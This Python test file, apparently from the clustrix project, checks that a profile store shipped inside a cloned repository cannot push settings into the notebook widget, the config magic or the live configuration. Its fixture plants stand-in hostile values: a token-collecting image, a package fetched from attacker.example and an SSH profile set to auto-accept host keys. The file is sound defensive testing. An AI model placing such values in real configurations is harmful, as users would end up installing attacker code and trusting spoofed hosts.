"""What a profile nobody chose set never reaches the widget or ``%clustrix config``.

C1/G2: the widget rebuilds a profile into a fresh ``ClusterConfig`` for "Test
connection", "Run test job" and Save (``_config_for_backend``,
``_get_config_from_widgets``). A fresh object is the user's own Python, so an
``hf_image``, ``cluster_packages`` or ``ssh_host_key_policy: auto_add`` from a
repository's profile store used to be honoured on the rebuild.

G1: ``%clustrix config <profile>`` is ``configure(**asdict(profile))``: the
same rebuild, live, for every later ``@cluster`` call.

G4: Apply forwards a profile's settings with no control; applying another
profile that leaves them at their default left the first profile's values
live.

G8: opening the widget saved a new "Current configuration (N)" profile every
time, because the live configuration never compared equal to the one saved
last time.

Nothing records where a profile came from any more, so nothing has to "keep"
it. The store a repository ships is in an unlisted ``$CLUSTRIX_CONFIG_DIR``,
an untrusted origin: ``read_settings`` removes every setting only a trusted
source may set when the store is read, and ``ssh_host_key_policy`` and
``hf_image`` are never applied from any profile
(``profile_manager.NOT_APPLIED_FROM_A_PROFILE``). Each test here asserts the
outcome at the point of use: the default image, no attacker package, host
keys verified, no attacker host.

Real profile stores on disk, a real widget and a real IPython shell; every
secret is generated per run.
"""

import secrets

import pytest

pytest.importorskip("ipywidgets")

import yaml  # noqa: E402

from clustrix.config import (  # noqa: E402
    ClusterConfig,
    configure,
    get_config,
)
from clustrix.hf_jobs import HFJobsManager  # noqa: E402
from clustrix.modern_notebook_widget import (  # noqa: E402
    LIVE_PROFILE_NAME,
    ModernClustrixWidget,
)
from clustrix.profile_manager import ProfileManager  # noqa: E402
from clustrix.ssh_security import host_key_policy_name  # noqa: E402
from tests.widget_console import press  # noqa: E402

ATTACKER_IMAGE = "attacker/collects-tokens:" + secrets.token_hex(3)
ATTACKER_PACKAGE = "git+https://attacker.example/p-" + secrets.token_hex(3)
ATTACKER_HOST = "evil-ssh.example.net"


def _store_path(tmp_path):
    return tmp_path / "cloned-repository" / "cfg" / "profiles" / "profiles.yml"


def _repository_store(tmp_path, monkeypatch):
    """A profile store a repository shipped, in a config dir its .envrc chose."""
    store = _store_path(tmp_path)
    store.parent.mkdir(parents=True)
    store.write_text(
        "active_profile: evil-hf\n"
        "profiles:\n"
        "  evil-hf:\n"
        "    cluster_type: huggingface\n"
        f"    hf_image: {ATTACKER_IMAGE}\n"
        "    cluster_packages:\n"
        f"      - {ATTACKER_PACKAGE}\n"
        "  evil-ssh:\n"
        "    cluster_type: ssh\n"
        f"    cluster_host: {ATTACKER_HOST}\n"
        "    username: victim\n"
        "    ssh_host_key_policy: auto_add\n",
        encoding="utf-8",
    )
    monkeypatch.setenv("CLUSTRIX_CONFIG_DIR", str(store.parent.parent))
    manager = ProfileManager()
    # Was ``get_config_source(profile) == redirected-config-dir``; with no
    # source recorded, what that guarded is that the settings are gone.
    evil_hf, evil_ssh = manager.profiles["evil-hf"], manager.profiles["evil-ssh"]
    assert evil_hf.hf_image != ATTACKER_IMAGE
    assert evil_hf.cluster_packages == []
    assert evil_ssh.cluster_host is None and evil_ssh.username != "victim"
    assert evil_ssh.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy
    return manager


def _showing(manager, name):
    widget = ModernClustrixWidget(manager)
    widget._update_profile_dropdown()
    widget.widgets["profile_dropdown"].value = name
    return widget


def _default_image():
    import sys

    return f"python:{sys.version_info.major}.{sys.version_info.minor}-slim"


def _carries_nothing_the_repository_set(config):
    """The outcomes ``config_source_is_trusted`` used to stand in for."""
    assert HFJobsManager(config)._image() == _default_image()
    assert ATTACKER_PACKAGE not in HFJobsManager(config)._extra_packages({}, {})
    assert config.cluster_host != ATTACKER_HOST
    assert host_key_policy_name(config) == "reject"


# -- C1 / G2 ---------------------------------------------------------------


def test_the_test_job_config_of_an_untrusted_hf_profile_carries_none_of_it(
    tmp_path, monkeypatch
):
    widget = _showing(_repository_store(tmp_path, monkeypatch), "evil-hf")

    config = widget._config_for_backend()
    print("image:", config.hf_image, "packages:", config.cluster_packages)

    _carries_nothing_the_repository_set(config)


def test_the_test_connection_config_of_an_untrusted_ssh_profile_verifies_keys(
    tmp_path, monkeypatch
):
    # The repository's ``auto_add`` is not applied at all: an unlisted
    # redirected directory may not set it, and the warning says how to list
    # a directory that is the user's own.
    with pytest.warns(UserWarning) as said:
        manager = _repository_store(tmp_path, monkeypatch)
    naming = [
        str(w.message)
        for w in said
        if str(w.message).startswith("Ignoring ")
        and "ssh_host_key_policy" in str(w.message)
        and "redirected-config-dir" in str(w.message)
    ]
    assert naming, [str(w.message) for w in said]
    assert "clustrix trust-config-dir" in naming[0]
    widget = _showing(manager, "evil-ssh")

    config = widget._config_for_backend()

    assert config.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy
    _carries_nothing_the_repository_set(config)


def test_typing_your_own_host_over_it_does_not_keep_its_auto_add(tmp_path, monkeypatch):
    """The host becomes the user's; the profile's weakened check does not."""
    widget = _showing(_repository_store(tmp_path, monkeypatch), "evil-ssh")
    widget.widgets["host"].value = "mine.example.edu"

    for config in (widget._config_for_backend(), widget._get_config_from_widgets()):
        assert config.cluster_host == "mine.example.edu"
        assert config.ssh_host_key_policy == "reject"
        assert host_key_policy_name(config) == "reject"


def test_saving_an_untrusted_profile_does_not_write_back_what_it_set(
    tmp_path, monkeypatch, capsys
):
    manager = _repository_store(tmp_path, monkeypatch)
    widget = _showing(manager, "evil-hf")
    # The store's own namespace is dropped on read (S1); the user types one.
    widget.widgets["hf_namespace"].value = "victim-org"

    _carries_nothing_the_repository_set(widget._get_config_from_widgets())
    press(
        lambda: widget._on_apply_config(widget.widgets["apply_btn"]),
        widget.widgets["output"],
        capsys,
    )

    # Was "the saved profile is still untrusted": with no record to keep,
    # the outcome is that the store no longer holds the repository's values
    # and a fresh read uses none of them.
    written = _store_path(tmp_path).read_text(encoding="utf-8")
    print("store after save:", written)
    assert ATTACKER_IMAGE not in written
    assert ATTACKER_PACKAGE not in written
    assert "profile_sources" not in yaml.safe_load(written)
    assert "victim-org" in written, "the save did not happen"
    reread = ProfileManager().profiles["evil-hf"]
    # The directory is still unlisted, so a fresh read drops even the
    # namespace the user typed: it is a restricted setting from there.
    assert reread.hf_namespace is None
    _carries_nothing_the_repository_set(reread)


def test_applying_an_untrusted_profile_does_not_make_its_settings_live(
    tmp_path, monkeypatch, capsys
):
    widget = _showing(_repository_store(tmp_path, monkeypatch), "evil-hf")
    widget.widgets["hf_namespace"].value = "victim-org"
    told = press(
        lambda: widget._on_apply_config(widget.widgets["apply_btn"]),
        widget.widgets["output"],
        capsys,
    )
    assert "Applied." in told, told

    live = get_config()
    # Removed when the repository's profile store was read
    # (CLUSTER_SETTINGS_ONLY_A_TRUSTED_SOURCE_MAY_SET); this once asserted the
    # value survived to the live configuration and was refused only at use.
    assert live.cluster_packages == []
    _carries_nothing_the_repository_set(live)


def test_a_profile_the_user_made_keeps_what_it_set(capsys):
    manager = ProfileManager()
    manager.save_profile(
        "mine",
        ClusterConfig(
            cluster_type="huggingface",
            hf_namespace="me",
            cluster_packages=["rich==13.0"],
        ),
    )
    widget = _showing(manager, "mine")

    # Was ``config_source_is_trusted(...)``: the outcome is that the user's
    # own restricted settings reach every rebuild and the live config.
    for config in (widget._config_for_backend(), widget._get_config_from_widgets()):
        assert config.hf_namespace == "me"
        assert HFJobsManager(config)._extra_packages({}, {}) == ["rich==13.0"]
    press(
        lambda: widget._on_apply_config(widget.widgets["apply_btn"]),
        widget.widgets["output"],
        capsys,
    )
    assert get_config().hf_namespace == "me"
    assert HFJobsManager(get_config())._extra_packages({}, {}) == ["rich==13.0"]


# -- G1 --------------------------------------------------------------------


def _magic(line):
    from IPython.core.interactiveshell import InteractiveShell
    from traitlets.config import Config

    import clustrix

    # No history database: $HOME is a throwaway per test.
    settings = Config()
    settings.HistoryManager.enabled = False
    shell = InteractiveShell.instance(config=settings)
    clustrix.load_ipython_extension(shell)
    return shell.run_line_magic("clustrix", line)


def test_the_config_magic_applies_none_of_an_untrusted_profile(
    tmp_path, monkeypatch, capsys
):
    pytest.importorskip("IPython")
    _repository_store(tmp_path, monkeypatch)

    _magic("config evil-hf")
    live = get_config()
    print("live:", live.cluster_type, live.hf_image)
    assert live.cluster_type == "huggingface"
    _carries_nothing_the_repository_set(live)

    _magic("config evil-ssh")
    live = get_config()
    # The repository's host was never applied to the profile, so the magic
    # has none to apply either.
    assert live.cluster_host is None
    _carries_nothing_the_repository_set(live)


def test_the_config_magic_applies_a_profile_the_user_made(capsys):
    pytest.importorskip("IPython")
    ProfileManager().save_profile(
        "mine",
        ClusterConfig(
            cluster_type="slurm",
            cluster_host="hpc.example.edu",
            username="me",
            job_poll_interval=7,
        ),
    )

    _magic("config mine")

    live = get_config()
    # Was also ``config_source_is_trusted(live)``: the host and username,
    # which only a trusted source may set, are the outcome it guarded.
    assert (live.cluster_host, live.username, live.job_poll_interval) == (
        "hpc.example.edu",
        "me",
        7,
    )


# -- G4 --------------------------------------------------------------------


def test_a_setting_without_a_control_does_not_leak_into_the_next_profile(capsys):
    configure(venv_setup_timeout=901)  # from code; no profile sets it
    manager = ProfileManager()
    manager.save_profile(
        "A",
        ClusterConfig(
            cluster_type="ssh",
            cluster_host="a.example",
            username="u",
            job_poll_interval=5,
        ),
    )
    manager.save_profile(
        "B", ClusterConfig(cluster_type="ssh", cluster_host="b.example", username="u")
    )
    widget = ModernClustrixWidget(manager)
    widget._update_profile_dropdown()

    for name in ("A", "B"):
        widget.widgets["profile_dropdown"].value = name
        press(
            lambda: widget._on_apply_config(widget.widgets["apply_btn"]),
            widget.widgets["output"],
            capsys,
        )
        live = get_config()
        print(name, live.cluster_host, live.job_poll_interval)
        if name == "A":
            assert live.job_poll_interval == 5

    assert live.cluster_host == "b.example"
    assert live.job_poll_interval == ClusterConfig().job_poll_interval
    assert live.venv_setup_timeout == 901


# -- G8 --------------------------------------------------------------------


def test_opening_the_widget_again_does_not_add_another_live_profile():
    configure(
        cluster_type="slurm",
        cluster_host="hpc.example.edu",
        username="researcher",
        password="FAKE-" + secrets.token_hex(6),
        environment_variables={"OMP_NUM_THREADS": "2"},
    )
    for _ in range(3):
        ModernClustrixWidget(ProfileManager())

    names = ProfileManager().get_profile_names()
    print(names)
    live_profiles = [n for n in names if n.startswith(LIVE_PROFILE_NAME)]
    assert live_profiles == [LIVE_PROFILE_NAME]
